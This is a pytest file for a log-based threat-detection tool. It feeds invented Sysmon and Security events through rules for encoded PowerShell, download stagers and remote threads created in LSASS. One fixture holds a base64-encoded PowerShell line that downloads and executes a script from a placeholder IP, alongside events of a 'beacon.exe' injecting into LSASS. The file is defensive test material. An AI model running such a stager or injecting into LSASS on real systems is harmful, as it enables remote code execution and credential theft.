"""Encoded PowerShell with nothing bad found in it, and threads started in LSASS.

Every value is invented.
"""

from __future__ import annotations

import base64
import json
from datetime import datetime, timedelta

import pytest

from huntwright.detect.native import has_encoded_command
from huntwright.detect.run import StoredAlert, packaged_rules_dir, run_detections
from huntwright.ingest.run import ingest_paths
from huntwright.store import CaseStore

START = datetime(2026, 12, 7, 9, 0, 0)
SYSMON = "Microsoft-Windows-Sysmon/Operational"


def _encode(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode()


def _stamp(minute: int) -> str:
    return (START + timedelta(minutes=minute)).strftime("%Y-%m-%dT%H:%M:%SZ")


def _sysmon_start(minute: int, host: str, command: str, parent: str = "C:\\Windows\\explorer.exe") -> dict:
    return {
        "EventID": 1,
        "Channel": SYSMON,
        "TimeGenerated": _stamp(minute),
        "Computer": host,
        "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "CommandLine": command,
        "ParentImage": parent,
        "User": "CORP\\pat",
    }


def _security_start(minute: int, host: str, command: str) -> dict:
    return {
        "EventID": 4688,
        "Channel": "Security",
        "TimeGenerated": _stamp(minute),
        "Computer": host,
        "NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "CommandLine": command,
        "ParentProcessName": "C:\\Windows\\System32\\cmd.exe",
        "SubjectUserName": "pat",
    }


def _thread(minute: int, host: str, source: str, target: str = "C:\\Windows\\System32\\lsass.exe") -> dict:
    return {
        "EventID": 8,
        "Channel": SYSMON,
        "TimeGenerated": _stamp(minute),
        "Computer": host,
        "SourceImage": source,
        "TargetImage": target,
        "SourceUser": "CORP\\pat",
    }


QUIET = _encode("Get-ChildItem C:\\Reports | Measure-Object")
STAGER = _encode("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.80/a.ps1')")


@pytest.fixture(scope="module")
def detected(tmp_path_factory: pytest.TempPathFactory) -> list[StoredAlert]:
    root = tmp_path_factory.mktemp("encoded")
    logs = root / "logs"
    logs.mkdir()
    rows = [
        # Three plain encoded starts on one host, spelled three ways, hours apart.
        _sysmon_start(0, "ws01", f"powershell.exe -NoProfile -EncodedCommand {QUIET}"),
        _sysmon_start(200, "ws01", f"powershell -e {QUIET}"),
        _sysmon_start(400, "ws01", f"cmd.exe /c powershell /ec {QUIET}"),
        # The same from a Security log with command lines, and one the log cut short.
        _security_start(5, "ws02", f"powershell.exe -enc {QUIET}"),
        _security_start(6, "ws02", f"powershell.exe -enc {QUIET[:-3]}"),
        # Only a cut-off payload.
        _sysmon_start(7, "ws03", "powershell -en JABjAGwAaQBlAG4AdA=="),
        # A deployment agent encodes its scripts as routine.
        _sysmon_start(8, "ws04", f"powershell.exe -enc {QUIET}", "C:\\Windows\\CCM\\CcmExec.exe"),
        # Flags that only look alike, and a readable command.
        _sysmon_start(9, "ws05", "powershell.exe -ExecutionPolicy Unrestricted -File C:\\Scripts\\report.ps1"),
        _sysmon_start(10, "ws05", "powershell.exe -Command Get-ChildItem C:\\Reports12345"),
        # A stager is the high alert's business, not this one's.
        _sysmon_start(11, "ws06", f"powershell.exe -w hidden -enc {STAGER}"),
        # Threads started in LSASS: by a stray program, by Windows itself, and in another process.
        _thread(20, "ws07", "C:\\Temp\\beacon.exe"),
        _thread(21, "ws08", "C:\\Windows\\System32\\csrss.exe"),
        _thread(22, "ws09", "C:\\Temp\\beacon.exe", "C:\\Windows\\System32\\notepad.exe"),
    ]
    (logs / "events.jsonl").write_text("".join(json.dumps(row) + "\n" for row in rows), encoding="utf-8")
    with CaseStore(root / "case.duckdb") as store:
        ingest_paths(store, [logs], workers=0)
        _report, alerts = run_detections(store, packaged_rules_dir())
    return alerts


def _hosts(alerts: list[StoredAlert], analytic: str) -> dict[str, StoredAlert]:
    found: dict[str, StoredAlert] = {}
    for alert in alerts:
        if alert.analytic_id == analytic:
            (host,) = [entity.value for entity in alert.entities if entity.type == "host"]
            assert host not in found, "one alert for each host"
            found[host] = alert
    return found


def test_plain_encoded_powershell_is_one_low_alert_for_each_host(detected: list[StoredAlert]) -> None:
    found = _hosts(detected, "HW-PS-002")
    assert set(found) == {"ws01", "ws02", "ws03"}
    assert all(alert.severity == "low" for alert in found.values())
    assert found["ws01"].evidence_count == 3
    assert (found["ws01"].event_time, found["ws01"].end_time) == (START, START + timedelta(minutes=400))
    assert "3 time(s)" in found["ws01"].description
    assert "1 could not be decoded" in found["ws02"].description
    assert "None of the commands could be decoded" in found["ws03"].description


def test_a_stager_is_reported_once_and_as_high(detected: list[StoredAlert]) -> None:
    assert set(_hosts(detected, "HW-PS-001")) == {"ws06"}
    assert "ws06" not in _hosts(detected, "HW-PS-002")


def test_a_thread_started_in_lsass_by_a_stray_program_is_high(detected: list[StoredAlert]) -> None:
    found = _hosts(detected, "sigma:hw-lsass-remote-thread")
    assert set(found) == {"ws07"}
    assert found["ws07"].severity == "high"
    assert "T1055" in found["ws07"].techniques and "T1003.001" in found["ws07"].techniques


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("powershell -e AAAAAAAAAAAA", True),
        ("powershell -ec AAAAAAAAAAAA", True),
        ("powershell -EnCoDeDcOmMaNd AAAAAAAAAAAA", True),
        ("powershell /enc AAAAAAAAAAAA", True),
        ("powershell -ExecutionPolicy Unrestricted", False),
        ("powershell -ep bypass -File a.ps1", False),
        ("powershell -enc short", False),
        ("powershell -Command Get-Date", False),
    ],
)
def test_the_encoded_flag_is_told_from_its_look_alikes(command: str, expected: bool) -> None:
    assert has_encoded_command(command) is expected
